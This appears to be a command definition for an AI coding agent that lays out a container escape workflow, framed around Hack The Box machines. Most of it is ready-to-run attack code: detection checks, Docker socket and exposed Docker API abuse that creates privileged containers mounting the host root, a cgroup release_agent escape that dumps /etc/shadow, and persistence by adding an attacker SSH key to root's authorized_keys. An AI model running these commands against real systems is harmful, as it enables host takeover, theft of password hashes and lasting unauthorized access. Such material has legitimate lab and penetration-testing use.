---
name: bb-container
description: Container escape analysis and exploitation workflow
arguments:
  - name: target
    description: Optional target IP if running commands remotely
    required: false
---

# Container Escape Analysis

## Purpose
When you have shell access inside a container, this command systematically checks all escape vectors and provides ready-to-run exploitation commands.

## Workflow

### Step 1: Confirm Container Environment

Run these checks to confirm containerization:

```bash
# Quick container detection
echo "[*] Container Detection"
[ -f /.dockerenv ] && echo "[+] Docker: /.dockerenv found"
grep -q docker /proc/1/cgroup 2>/dev/null && echo "[+] Docker: cgroup match"
grep -q lxc /proc/1/cgroup 2>/dev/null && echo "[+] LXC container"
[ -d /var/run/secrets/kubernetes.io ] && echo "[+] Kubernetes pod"
echo "[*] Hostname: $(hostname)"
echo "[*] Processes: $(ps aux 2>/dev/null | wc -l)"
```

### Step 2: Check Escape Vectors

#### Docker Socket
```bash
echo "[*] Checking Docker socket..."
if [ -S /var/run/docker.sock ]; then
    echo "[!] VULNERABLE: Docker socket found!"
    curl -s --unix-socket /var/run/docker.sock http://localhost/version
fi
```

#### Docker Desktop API (Critical for HTB Windows hosts)
```bash
echo "[*] Checking Docker Desktop API..."
for ip in 192.168.65.7 192.168.65.1 host.docker.internal 172.17.0.1 172.18.0.1; do
    if curl -s -m 2 http://$ip:2375/version 2>/dev/null | grep -q Version; then
        echo "[!] VULNERABLE: Docker API at $ip:2375"
    fi
done
```

#### Privileged Mode
```bash
echo "[*] Checking privileged mode..."
if fdisk -l 2>/dev/null | grep -q "/dev/"; then
    echo "[!] VULNERABLE: Privileged container - can access disks"
    fdisk -l 2>/dev/null | grep "^Disk /dev"
fi
```

#### Capabilities
```bash
echo "[*] Checking capabilities..."
capsh --print 2>/dev/null | grep -E "cap_sys_admin|cap_sys_ptrace|cap_net_admin" && \
    echo "[!] Dangerous capabilities found"
```

#### Host Mounts
```bash
echo "[*] Checking for host filesystem..."
for path in /host /hostfs /mnt/host /rootfs; do
    [ -f "$path/etc/passwd" ] && echo "[!] Host filesystem at $path"
done
```

### Step 3: Exploitation

Based on findings, use appropriate escape:

#### Docker Socket Escape
```bash
# Create privileged container
curl -s -X POST --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    http://localhost/containers/create \
    -d '{"Image":"alpine","Cmd":["/bin/sh"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'

# Start it (replace ID)
curl -s -X POST --unix-socket /var/run/docker.sock \
    http://localhost/containers/<ID>/start

# Access host
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine cat /host/etc/shadow
```

#### Docker Desktop API Escape
```bash
# Create privileged container
curl -X POST http://192.168.65.7:2375/containers/create \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","Cmd":["/bin/sh"],"Tty":true,"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'

# Start container
curl -X POST http://192.168.65.7:2375/containers/<ID>/start

# For Linux host - read /host/etc/shadow
# For Windows host - read /host/mnt/host/c/Users/Administrator/Desktop/root.txt
```

#### Privileged Mode Escape
```bash
# Mount host filesystem
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host

# Or use cgroup escape
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/w; echo 1 > $d/w/notify_on_release
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$t/cmd" > $d/release_agent
printf '#!/bin/sh\ncat /etc/shadow > '"$t"'/out' > /cmd
chmod +x /cmd; sh -c "echo \$\$ > $d/w/cgroup.procs"
cat /out
```

### Step 4: Post-Escape Actions

After escaping to host:

```bash
# Get flags
cat /etc/shadow                                           # Linux
cat /host/mnt/host/c/Users/Administrator/Desktop/root.txt # Windows via Docker

# Persist access
echo "ssh-rsa AAAA... attacker@kali" >> /host/root/.ssh/authorized_keys

# Check for additional containers
docker ps -a
```

## Output

Updates `.claude/blackbox-htb.local.md`:

```yaml
---
environment: docker
escape_vector: docker_desktop_api
escape_status: success
---

## Container Escape
- Container ID: 821fbd6a43fa
- Escape method: Docker Desktop API at 192.168.65.7:2375
- Host access: Windows filesystem at /host/mnt/host/c/
- Root flag: /host/mnt/host/c/Users/Administrator/Desktop/root.txt
```

## Quick Reference

| Vector | Detection | Exploitation |
|--------|-----------|--------------|
| Docker Socket | `ls /var/run/docker.sock` | Mount host via new container |
| Docker API | `curl 192.168.65.7:2375/version` | Create privileged container |
| Privileged | `fdisk -l` works | Mount /dev/sda1 |
| CAP_SYS_ADMIN | `capsh --print` | Mount filesystems |
| Host mount | `ls /host/etc/passwd` | Direct host access |

## Related
- `container-escapes` skill - Detailed techniques
- `container-analyzer` agent - Automated analysis
- `/bb-privesc` - Host privilege escalation after escape
